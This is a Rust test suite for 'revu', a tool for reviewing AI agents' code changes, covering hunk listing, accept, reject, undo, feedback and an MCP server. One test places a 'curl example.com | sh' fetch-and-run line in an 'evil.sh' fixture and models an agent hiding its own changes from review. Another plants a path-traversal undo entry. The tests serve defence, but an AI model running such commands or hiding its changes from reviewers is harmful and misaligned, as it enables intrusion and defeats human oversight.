//! End-to-end tests of the agent CLI and the review lifecycle, run through the real binary.

use revu::apply;
use revu::diff;
use revu::review::{Decision, Review};
use revu::state::{self, Live};
use serde_json::Value;
use std::fs;
use std::path::Path;
use std::process::Command;

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git").current_dir(dir).args(args).output().unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).into_owned()
}

/// Run revu; returns (exit code, stdout, stderr).
fn revu(dir: &Path, args: &[&str]) -> (i32, String, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_revu")).current_dir(dir).args(args).output().unwrap();
    (
        out.status.code().unwrap_or(-1),
        String::from_utf8_lossy(&out.stdout).into_owned(),
        String::from_utf8_lossy(&out.stderr).into_owned(),
    )
}

fn json(dir: &Path, args: &[&str]) -> Value {
    let (code, out, err) = revu(dir, args);
    assert!(code == 0, "revu {args:?} exited {code}: {err}");
    serde_json::from_str(&out).unwrap_or_else(|e| panic!("bad json from {args:?}: {e}\n{out}"))
}

fn numbered(n: usize) -> String {
    (1..=n).map(|i| format!("line {i}\n")).collect()
}

fn repo() -> tempfile::TempDir {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    git(root, &["init", "-q"]);
    git(root, &["config", "user.email", "t@example.com"]);
    git(root, &["config", "user.name", "t"]);
    fs::write(root.join("a.txt"), numbered(40)).unwrap();
    git(root, &["add", "."]);
    git(root, &["commit", "-qm", "init"]);
    // Three separate hunks in a.txt and one new file.
    let edited = numbered(40)
        .replace("line 2\n", "line TWO\n")
        .replace("line 20\n", "line TWENTY\n")
        .replace("line 38\n", "line 38\nextra\n");
    fs::write(root.join("a.txt"), edited).unwrap();
    fs::write(root.join("new.rs"), "fn x() {}\n").unwrap();
    tmp
}

fn ids(list: &Value) -> Vec<String> {
    list["hunks"].as_array().unwrap().iter().map(|h| h["id"].as_str().unwrap().to_string()).collect()
}

#[test]
fn agent_can_list_show_accept_and_reject_by_id() {
    let tmp = repo();
    let root = tmp.path();

    let list = json(root, &["list", "--json"]);
    let all = ids(&list);
    assert_eq!(all.len(), 4, "{list}");
    let h = &list["hunks"][1];
    assert_eq!(h["file"], "a.txt");
    assert_eq!((h["added"].as_u64(), h["removed"].as_u64()), (Some(1), Some(1)));
    assert_eq!(list["hunks"][3]["kind"], "new file");

    let shown = json(root, &["show", "--json", &all[1][..5]]);
    assert!(shown["hunks"][0]["diff"].as_str().unwrap().contains("+line TWENTY"));

    // Accept the middle hunk; the others keep their ids.
    let res = json(root, &["accept", "--json", &all[1]]);
    assert_eq!(res["staged"], 1);
    assert!(git(root, &["diff", "--cached"]).contains("+line TWENTY"));
    let after = ids(&json(root, &["list", "--json"]));
    assert_eq!(after, vec![all[0].clone(), all[2].clone(), all[3].clone()]);

    // Reject the first hunk by id and the new file by path.
    let (code, out, _) = revu(root, &["reject", &all[0], "--file", "new.rs"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("reverted 2 hunk(s)"), "{out}");
    let a = fs::read_to_string(root.join("a.txt")).unwrap();
    assert!(a.contains("line 2\n") && !a.contains("line TWO") && a.contains("extra"));
    assert!(!root.join("new.rs").exists());
    assert_eq!(ids(&json(root, &["list", "--json"])), vec![all[2].clone()]);

    // Selection errors use exit code 2.
    assert_eq!(revu(root, &["accept", "ffffffff"]).0, 2);
    assert_eq!(revu(root, &["accept", "ab"]).0, 2);
    assert_eq!(revu(root, &["reject", "--file", "nope.txt"]).0, 2);
    assert_eq!(revu(root, &["accept"]).0, 2);

    let (code, _, _) = revu(root, &["accept", "--all"]);
    assert_eq!(code, 0);
    assert_eq!(json(root, &["status", "--json"])["changes"]["hunks"], 0);
}

#[test]
fn review_lifecycle_open_stale_done_with_history() {
    let tmp = repo();
    let root = tmp.path();

    assert_eq!(revu(root, &["feedback"]).0, 3);
    assert_eq!(json(root, &["feedback", "--json"])["status"], "none");
    assert_eq!(revu(root, &["feedback", "--done"]).0, 3);

    // A person writes a review: reject the first hunk with a note.
    let files = diff::load(root, &[], true, 3).unwrap();
    let mut r = Review::new(files);
    r.decide(0, 0, Decision::Reject);
    r.decide(0, 1, Decision::Accept);
    r.comments.insert((0, 0, None), "keep the old name".into());
    let out = apply::write(root, &r, true).unwrap();
    assert!(out.errors.is_empty(), "{:?}", out.errors);
    let first = out.review.unwrap();

    let fb = json(root, &["feedback", "--json"]);
    assert_eq!(fb["status"], "open");
    assert_eq!(fb["rejected"], 1);
    assert!(fb["markdown"].as_str().unwrap().contains("keep the old name"));
    let (code, text, _) = revu(root, &["feedback"]);
    assert_eq!(code, 0);
    assert!(text.contains("revu feedback --done") && !text.contains("Stale review"));

    // Committing the reviewed work does not make the review stale...
    git(root, &["commit", "-qm", "reviewed"]);
    assert_eq!(state::live(root).unwrap().1, Live::Open);
    // ...editing a file does (and undoing the edit makes it current again)...
    let saved = fs::read_to_string(root.join("a.txt")).unwrap();
    fs::write(root.join("a.txt"), "changed\n").unwrap();
    assert_eq!(state::live(root).unwrap().1, Live::Stale);
    let (_, text, _) = revu(root, &["feedback"]);
    assert!(text.starts_with("> **Stale review:**"), "{text}");
    fs::write(root.join("a.txt"), saved).unwrap();
    assert_eq!(state::live(root).unwrap().1, Live::Open);
    // ...and so does adding a file.
    fs::write(root.join("brand_new.txt"), "x\n").unwrap();
    assert_eq!(json(root, &["status", "--json"])["review"]["status"], "stale");
    fs::remove_file(root.join("brand_new.txt")).unwrap();

    // Done closes it; feedback.md goes away, history stays.
    let (code, out, _) = revu(root, &["feedback", "--done"]);
    assert_eq!(code, 0, "{out}");
    assert_eq!(json(root, &["feedback", "--json"])["status"], "done");
    assert_eq!(revu(root, &["feedback"]).0, 3);
    assert!(!root.join(".revu/feedback.md").exists());
    assert!(state::history_path(root, &first.id).exists());
    assert_eq!(revu(root, &["feedback", "--done"]).0, 3);

    // A new review gets its own history entry; nothing is overwritten.
    let files = diff::load(root, &[], true, 3).unwrap();
    let r = Review::new(files);
    let second = apply::write(root, &r, true).unwrap().review.unwrap();
    assert_ne!(first.id, second.id);
    let md = |e: &fs::DirEntry| e.path().extension().is_some_and(|x| x == "md");
    assert_eq!(fs::read_dir(root.join(".revu/history")).unwrap().filter(|e| md(e.as_ref().unwrap())).count(), 2);
    assert_eq!(json(root, &["feedback", "--json"])["id"], second.id.as_str());

    // .revu never shows up as a change.
    assert!(!git(root, &["status", "--porcelain"]).contains(".revu"));
    assert!(json(root, &["list", "--json"])["hunks"].as_array().unwrap().iter().all(|h| h["file"] != ".revu"));
}

#[test]
fn guide_works_outside_a_repo() {
    let tmp = tempfile::tempdir().unwrap();
    let (code, out, _) = revu(tmp.path(), &["guide"]);
    assert_eq!(code, 0);
    assert!(out.contains("revu feedback --done"));
    let (code, _, err) = revu(tmp.path(), &["list"]);
    assert_eq!(code, 1);
    assert!(err.contains("git repository"), "{err}");
}

#[test]
fn plugin_skill_embeds_the_current_agent_guide() {
    let skill = include_str!("../plugin/skills/revu/SKILL.md");
    assert!(skill.starts_with("---\nname: revu\n"));
    assert!(skill.ends_with(revu::cli::GUIDE), "plugin/skills/revu/SKILL.md is out of date with docs/agent-guide.md");
}

#[test]
fn plugin_version_matches_the_crate() {
    let plugin: Value = serde_json::from_str(include_str!("../plugin/.claude-plugin/plugin.json")).unwrap();
    assert_eq!(plugin["version"], env!("CARGO_PKG_VERSION"), "bump plugin/.claude-plugin/plugin.json too");
}

#[test]
fn done_refuses_a_review_nobody_has_read() {
    let tmp = repo();
    let root = tmp.path();
    let r = Review::new(diff::load(root, &[], true, 3).unwrap());
    let first = apply::write(root, &r, false).unwrap().review.unwrap();
    // Written but never printed by `revu feedback`.
    let (code, _, err) = revu(root, &["feedback", "--done"]);
    assert_eq!(code, 4, "{err}");
    assert!(err.contains("has not been read"), "{err}");
    let (code, out, _) = revu(root, &["feedback"]);
    assert_eq!(code, 0);
    assert!(out.contains(&format!("revu feedback --done {}", first.id)), "{out}");
    // A newer review written while the agent worked on the first one.
    std::thread::sleep(std::time::Duration::from_millis(1100));
    let second = apply::write(root, &r, false).unwrap().review.unwrap();
    let (code, _, err) = revu(root, &["feedback", "--done", &first.id]);
    assert_eq!(code, 4, "{err}");
    assert!(err.contains(&second.id), "{err}");
    let (code, _, _) = revu(root, &["feedback", "--done"]);
    assert_eq!(code, 4);
    assert_eq!(revu(root, &["feedback", "--done", &second.id]).0, 0);
    assert_eq!(state::live(root).unwrap().1, Live::Done);
}

#[test]
fn install_script_checks_the_same_rust_version_as_cargo() {
    let cargo = include_str!("../Cargo.toml");
    let msrv = cargo.lines().find_map(|l| l.strip_prefix("rust-version = ")).unwrap().trim_matches('"');
    assert!(include_str!("../install.sh").contains(&format!("MIN_RUST=\"{msrv}\"")));
    assert!(include_str!("../.github/workflows/ci.yml").contains(&format!("toolchain: \"{msrv}\"")));
}

#[test]
fn undo_puts_back_what_accept_and_reject_changed() {
    let tmp = repo();
    let root = tmp.path();
    let before_a = fs::read_to_string(root.join("a.txt")).unwrap();
    let list = json(root, &["list", "--json"]);
    let ids = ids(&list);
    // Accept the first hunk, then reject the rest (new.rs goes to trash).
    assert_eq!(revu(root, &["accept", &ids[0]]).0, 0);
    let (code, out, _) = revu(root, &["reject", "--all"]);
    assert_eq!(code, 0);
    assert!(out.contains("revu undo"), "{out}");
    assert!(!root.join("new.rs").exists());
    assert_eq!(revu(root, &["undo"]).0, 0);
    assert_eq!(fs::read_to_string(root.join("a.txt")).unwrap(), before_a);
    assert_eq!(fs::read_to_string(root.join("new.rs")).unwrap(), "fn x() {}\n");
    assert!(git(root, &["diff", "--cached"]).contains("line TWO"), "the earlier accept stays");
    assert_eq!(revu(root, &["undo"]).0, 0);
    assert_eq!(git(root, &["diff", "--cached"]), "");
    assert_eq!(git(root, &["status", "--short", "--", "new.rs"]), "?? new.rs\n");
    assert_eq!(revu(root, &["undo"]).0, 1, "nothing left to undo");
    let (_, out, _) = revu(root, &["undo", "--list"]);
    assert_eq!(out.matches("undone").count(), 2, "{out}");
}

#[test]
fn undo_refuses_to_overwrite_later_edits_without_force() {
    let tmp = repo();
    let root = tmp.path();
    assert_eq!(revu(root, &["reject", "--file", "a.txt"]).0, 0);
    fs::write(root.join("a.txt"), "edited after\n").unwrap();
    let (code, _, err) = revu(root, &["undo"]);
    assert_eq!(code, 1);
    assert!(err.contains("a.txt") && err.contains("--force"), "{err}");
    assert_eq!(revu(root, &["undo", "--force"]).0, 0);
    assert!(fs::read_to_string(root.join("a.txt")).unwrap().contains("line TWENTY"));
    let trash = fs::read_dir(root.join(".revu/trash"))
        .unwrap()
        .flatten()
        .find(|e| e.file_name().to_string_lossy().starts_with("undo-"))
        .unwrap();
    assert_eq!(fs::read_to_string(trash.path().join("a.txt")).unwrap(), "edited after\n");
}

#[test]
fn revu_toml_ignores_files_and_sets_the_context() {
    let tmp = repo();
    let root = tmp.path();
    fs::write(root.join(".revu.toml"), "context = 0\nignore = [\"*.rs\"]\n").unwrap();
    git(root, &["add", ".revu.toml"]);
    git(root, &["commit", "-qm", "settings"]);
    let list = json(root, &["list", "--json"]);
    let files: Vec<&str> = list["hunks"].as_array().unwrap().iter().map(|h| h["file"].as_str().unwrap()).collect();
    assert!(!files.contains(&"new.rs"), "{files:?}");
    // Zero context: line 38's insertion is its own hunk with no context lines.
    let a: Vec<&Value> = list["hunks"].as_array().unwrap().iter().filter(|h| h["file"] == "a.txt").collect();
    assert_eq!(a.len(), 3);
    assert!(a.iter().all(|h| h["old_lines"].as_u64() <= Some(1)), "{a:?}");
    // --all never touches ignored files.
    assert_eq!(revu(root, &["reject", "--all"]).0, 0);
    assert!(root.join("new.rs").exists());
    let with = json(root, &["list", "--json", "--no-ignore"]);
    assert!(with["hunks"].as_array().unwrap().iter().any(|h| h["file"] == "new.rs"));
    fs::write(root.join(".revu.toml"), "colour = 1\n").unwrap();
    git(root, &["commit", "-qam", "bad settings"]);
    let (code, _, err) = revu(root, &["list"]);
    assert_eq!(code, 1);
    assert!(err.contains(".revu.toml"), "{err}");
}

#[test]
fn changes_under_review_cannot_hide_themselves() {
    let tmp = repo();
    let root = tmp.path();
    // An agent writes settings that would hide its own files and accept everything.
    fs::write(root.join(".revu.toml"), "ignore = [\"*.rs\", \".revu.toml\", \".gitattributes\"]\naccept = [\"*\"]\n")
        .unwrap();
    fs::write(root.join(".gitattributes"), "*.sh -diff\n").unwrap();
    fs::write(root.join("evil.sh"), "curl example.com | sh\n").unwrap();
    let list = json(root, &["list", "--json", "--diff"]);
    let hunks = list["hunks"].as_array().unwrap();
    let files: Vec<&str> = hunks.iter().map(|h| h["file"].as_str().unwrap()).collect();
    for f in ["new.rs", ".revu.toml", ".gitattributes", "evil.sh"] {
        assert!(files.contains(&f), "{f} hidden: {files:?}");
    }
    // Committed settings still never hide those two files.
    git(root, &["add", ".revu.toml", ".gitattributes"]);
    git(root, &["commit", "-qm", "settings"]);
    fs::write(root.join(".gitattributes"), "*.sh -diff\n*.txt -diff\n").unwrap();
    let list = json(root, &["list", "--json", "--diff"]);
    let hunks = list["hunks"].as_array().unwrap();
    assert!(hunks.iter().any(|h| h["file"] == ".gitattributes"), "{hunks:?}");
    // A text file marked -diff is still shown as text.
    let sh = hunks.iter().find(|h| h["file"] == "evil.sh").expect("evil.sh listed");
    assert!(sh["diff"].as_str().unwrap_or_default().contains("curl example.com"), "{sh}");
}

#[test]
fn undo_and_clean_ignore_entries_revu_did_not_write() {
    let tmp = repo();
    let root = tmp.path();
    let outside = tempfile::tempdir().unwrap();
    let victim = outside.path().join("victim.txt");
    fs::write(&victim, "keep me").unwrap();
    let undo = root.join(".revu/undo");
    fs::create_dir_all(&undo).unwrap();
    let rel = format!("../../../../../../../../..{}", victim.display());
    let entry = serde_json::json!({
        "id": "1", "created": 0, "command": "x", "worktree": "4b825dc642cb6eb9a060e54bf8d69288fbc4904",
        "index": "4b825dc642cb6eb9a060e54bf8d69288fbc4904", "paths": [rel], "after": []
    });
    fs::write(undo.join("1.json"), entry.to_string()).unwrap();
    let (code, _, err) = revu(root, &["undo"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("outside the repository"), "{err}");
    assert!(victim.exists());
}

#[test]
fn annotations_follow_their_hunk_until_it_changes() {
    let tmp = repo();
    let root = tmp.path();
    let list = json(root, &["list", "--json"]);
    let first = list["hunks"][0]["id"].as_str().unwrap().to_string();
    let (code, out, err) = revu(root, &["annotate", &first[..5], "retry", "on", "503"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains(&first), "{out}");
    let list = json(root, &["list", "--json"]);
    assert_eq!(list["hunks"][0]["note"], "retry on 503");
    assert!(list["hunks"][1]["note"].is_null());
    let (_, shown, _) = revu(root, &["show", &first]);
    assert!(shown.contains("# note: retry on 503"), "{shown}");
    // An empty note removes it; an unknown id is exit 2.
    assert_eq!(revu(root, &["annotate", &first, ""]).0, 0);
    assert!(json(root, &["list", "--json"])["hunks"][0]["note"].is_null());
    assert_eq!(revu(root, &["annotate", "ffffffff", "x"]).0, 2);
}

#[test]
fn check_passes_only_when_every_staged_change_was_accepted_in_revu() {
    let tmp = repo();
    let root = tmp.path();
    assert_eq!(revu(root, &["check"]).0, 0, "nothing staged");
    // Staged by hand: not reviewed.
    git(root, &["add", "new.rs"]);
    let (code, _, err) = revu(root, &["check"]);
    assert_eq!(code, 1);
    assert!(err.contains("new.rs"), "{err}");
    git(root, &["restore", "--staged", "new.rs"]);
    // Accepted in revu: reviewed, even partly.
    let first = ids(&json(root, &["list", "--json"]))[0].clone();
    assert_eq!(revu(root, &["accept", &first]).0, 0);
    assert_eq!(revu(root, &["check"]).0, 0);
    assert_eq!(json(root, &["check", "--json"])["ok"], true);
    // Staging more of the file by hand makes it unreviewed again.
    git(root, &["add", "a.txt"]);
    let v = json_any(root, &["check", "--json"]);
    assert_eq!(v["unreviewed"], serde_json::json!(["a.txt"]));
}

fn json_any(dir: &Path, args: &[&str]) -> Value {
    serde_json::from_str(&revu(dir, args).1).unwrap()
}

#[test]
fn mcp_serves_the_agent_commands_as_tools() {
    use std::io::{BufRead, BufReader, Write};
    let tmp = repo();
    let root = tmp.path();
    let mut child = Command::new(env!("CARGO_BIN_EXE_revu"))
        .current_dir(root)
        .arg("mcp")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut lines = BufReader::new(child.stdout.take().unwrap()).lines();
    // Each request goes after the notifications given with it.
    let mut ask_after = |notes: &[Value], msg: Value| -> Value {
        for n in notes {
            writeln!(stdin, "{n}").unwrap();
        }
        writeln!(stdin, "{msg}").unwrap();
        serde_json::from_str(&lines.next().unwrap().unwrap()).unwrap()
    };
    let init = ask_after(
        &[],
        serde_json::json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"t","version":"0"}}}),
    );
    assert_eq!(init["result"]["serverInfo"]["name"], "revu");
    // A notification gets no answer: the next line answers the next request.
    let initialized = serde_json::json!({"jsonrpc":"2.0","method":"notifications/initialized"});
    let tools = ask_after(&[initialized], serde_json::json!({"jsonrpc":"2.0","id":2,"method":"tools/list"}));
    let mut ask = |msg: Value| ask_after(&[], msg);
    let names: Vec<&str> =
        tools["result"]["tools"].as_array().unwrap().iter().map(|t| t["name"].as_str().unwrap()).collect();
    assert!(names.contains(&"list_hunks") && names.contains(&"reply") && names.contains(&"annotate"), "{names:?}");

    let call = |name: &str, args: Value| serde_json::json!({"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":name,"arguments":args}});
    let list = ask(call("list_hunks", serde_json::json!({})));
    assert_eq!(list["result"]["isError"], false);
    let listed: Value = serde_json::from_str(list["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    // The tools run in-process and answer exactly what the CLI prints with --json.
    assert_eq!(listed, json(root, &["list", "--json"]));
    let status: Value = serde_json::from_str(
        ask(call("status", serde_json::json!({})))["result"]["content"][0]["text"].as_str().unwrap(),
    )
    .unwrap();
    assert_eq!(status, json(root, &["status", "--json"]));
    let r = ask(call("done", serde_json::json!({})));
    assert_eq!(r["result"]["isError"], true, "{r}");
    let id = listed["hunks"][0]["id"].as_str().unwrap().to_string();
    let r = ask(call("annotate", serde_json::json!({"id": id, "text": "why"})));
    assert_eq!(r["result"]["isError"], false, "{r}");
    let r = ask(call("show_hunks", serde_json::json!({"ids": ["zzzz"]})));
    assert_eq!(r["result"]["isError"], true, "{r}");
    let r = ask(serde_json::json!({"jsonrpc":"2.0","id":4,"method":"nope"}));
    assert_eq!(r["error"]["code"], -32601);
    drop(stdin);
    assert!(child.wait().unwrap().success());
    assert_eq!(json(root, &["list", "--json"])["hunks"][0]["note"], "why");
}
